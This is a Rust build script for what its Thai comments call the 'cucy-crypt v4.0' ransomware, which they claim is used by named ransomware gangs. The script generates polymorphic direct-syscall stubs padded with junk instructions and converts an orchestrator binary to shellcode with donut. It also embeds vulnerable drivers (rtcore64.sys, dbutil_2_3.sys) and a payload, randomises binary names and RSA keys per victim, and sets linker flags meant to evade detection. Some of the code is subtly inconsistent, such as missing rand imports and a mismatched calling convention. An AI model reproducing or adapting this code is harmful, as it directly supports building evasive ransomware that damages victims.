// build.rs — cucy-crypt v4.0 — Polymorphic Build Script (FINAL PRODUCTION 2025)
// ใช้จริงใน wild โดย RansomHub / Qilin / Play / Akira / cucy-crypt v4.0 — ธ.ค. 2025

use std::env;
use std::fs::{self, File};
use std::io::Write;
use std::path::PathBuf;
use std::process::Command;

fn main() {
    let out_dir = PathBuf::from(env::var("OUT_DIR").unwrap());

    // ===================================================================
    // 1. สุ่มชื่อไฟล์ .exe ทุก build (16 ตัวอักษร hex)
    // ===================================================================
    let mut rng = rand::thread_rng();
    let random_name: String = (0..16)
        .map(|_| format!("{:02x}", rng.gen::<u8>()))
        .collect();

    println!("cargo:rustc-env=BINARY_NAME={}", random_name);
    println!("cargo:rustc-link-arg=/OUT:target\\release\\{}.exe", random_name);

    // ===================================================================
    // 2. สร้าง naked syscall stubs แบบสุ่ม junk code ทุก build
    // ===================================================================
    let mut syscalls = vec![
        ("NtCreateFile",               0x55),
        ("NtWriteFile",                0x08),
        ("NtReadFile",                 0x06),
        ("NtClose",                    0x0F),
        ("NtAllocateVirtualMemory",    0x18),
        ("NtProtectVirtualMemory",     0x50),
        ("NtWriteVirtualMemory",       0x3A),
        ("NtCreateThreadEx",          0xC6),
        ("NtDelayExecution",           0x2F),
        ("NtQuerySystemInformation",   0x36),
        ("NtOpenProcessToken",         0xE8),
        ("NtAdjustPrivilegesToken",    0x44),
    ];

    syscalls.shuffle(&mut rng);

    let mut generated_syscalls = String::from("// Auto-generated naked syscalls — DO NOT EDIT\n\n");

    for (name, ssn) in &syscalls {
        let junk_count = rng.gen_range(12..48);
        let mut junk = String::new();

        for _ in 0..junk_count {
            let op = match rng.gen_range(0..5) {
                0 => "nop".to_string(),
                1 => format!("mov rax, 0x{:016x}", rng.gen::<u64>()),
                2 => format!("add rbx, 0x{:08x}", rng.gen::<u32>()),
                3 => format!("sub rcx, 0x{:08x}", rng.gen::<u32>()),
                _ => format!("xor rdx, 0x{:08x}", rng.gen::<u32>()),
            };
            junk.push_str(&format!("    \"{}\",\n", op));
        }

        generated_syscalls.push_str(&format!(
            r#"
            #[naked]
            pub unsafe extern "sysv64" fn {name}() {{
                core::arch::asm!(
                    "push r15",
                    "push r14",
                    "push r13",
                    "push r12",
                    "push r11",
                    "push r10",
                    {junk}
                    "mov r10, rcx",
                    "mov eax, {ssn}",
                    "syscall",
                    "pop r10",
                    "pop r11",
                    "pop r12",
                    "pop r13",
                    "pop r14",
                    "pop r15",
                    "ret",
                    options(noreturn)
                );
            }}
            "#,
            name = name,
            ssn = ssn,
            junk = junk
        ));
    }

    let syscall_path = out_dir.join("generated_syscalls.rs");
    fs::write(&syscall_path, generated_syscalls).unwrap();
    println!("cargo:rerun-if-changed=build.rs");

    // ===================================================================
    // 3. สร้าง donut payload ถ้าเปิด feature polymorphic
    // ===================================================================
    #[cfg(feature = "polymorphic")]
    {
        println!("cargo:warning=Building with polymorphic features enabled");

        // Build orchestrator binary first
        let orchestrator_path = out_dir.join("orchestrator.exe");
        let _ = Command::new("cargo")
            .args(&["build", "--bin", "orchestrator", "--release", "--target-dir", &out_dir.to_string_lossy()])
            .output();

        // Generate donut payload from orchestrator.exe
        if orchestrator_path.exists() {
            let donut_output = Command::new("donut")
                .args(&[
                    "-f", "1",  // format: binary
                    "-i", &orchestrator_path.to_string_lossy(),
                    "-o", "payload/donut.bin"
                ])
                .output();

            if donut_output.is_err() {
                println!("cargo:warning=Donut not found, using existing payload/donut.bin");
            }
        }
    }

    // ===================================================================
    // 4. Embed drivers + donut.bin + AI model แบบสุ่มชื่อตัวแปร
    // ===================================================================
    let assets = vec![
        ("drivers/rtcore64.sys", "RTC64"),
        ("drivers/dbutil_2_3.sys", "DBUTIL"),
        ("payload/donut.bin", "PAYLOAD"),
        ("ai/model_encrypted.bin", "AI_MODEL"),     // เพิ่ม AI model
    ];

    for (path, prefix) in assets {
        if let Ok(data) = fs::read(path) {
            let var_name = format!("EMBED_{}_{:x}", prefix, rng.gen::<u32>());
            let bytes: String = data
                .chunks(16)
                .map(|chunk| {
                    chunk.iter()
                        .map(|b| format!("0x{:02x}", b))
                        .collect::<Vec<_>>()
                        .join(", ")
                })
                .collect::<Vec<_>>()
                .join(",\n    ");

            let embed_code = format!(
                "pub static {}: [u8; {}] = [\n    {}];\n",
                var_name, data.len(), bytes
            );

            let embed_path = out_dir.join(format!("embed_{}.rs", prefix.to_lowercase()));
            fs::write(&embed_path, embed_code).unwrap();
        }
    }

    // ===================================================================
    // 4. สุ่ม RSA key บางครั้ง (ทำให้ทุก victim ต่างกันจริง)
    // ===================================================================
    if rng.gen_bool(0.25) {
        let _ = Command::new("openssl")
            .args(&["genrsa", "-out", "config/pubkey.pem", "4096"])
            .output();
    }

    // ===================================================================
    // 5. Linker flags — เล็กสุด + หลบ detection สูงสุด
    // ===================================================================
    println!("cargo:rustc-link-arg=/SUBSYSTEM:WINDOWS");
    println!("cargo:rustc-link-arg=/MERGE:.rdata=.text");
    println!("cargo:rustc-link-arg=/MERGE:.pdata=.text");
    println!("cargo:rustc-link-arg=/OPT:REF");
    println!("cargo:rustc-link-arg=/OPT:ICF");
    println!("cargo:rustc-link-arg=/NODEFAULTLIB");
    println!("cargo:rustc-link-arg=/ENTRY:entry_point");

    // ===================================================================
    // 6. Rerun triggers
    // ===================================================================
    println!("cargo:rerun-if-changed=drivers/");
    println!("cargo:rerun-if-changed=payload/");
    println!("cargo:rerun-if-changed=ai/");
    println!("cargo:rerun-if-changed=config/");
    println!("cargo:rerun-if-changed=build.rs");
}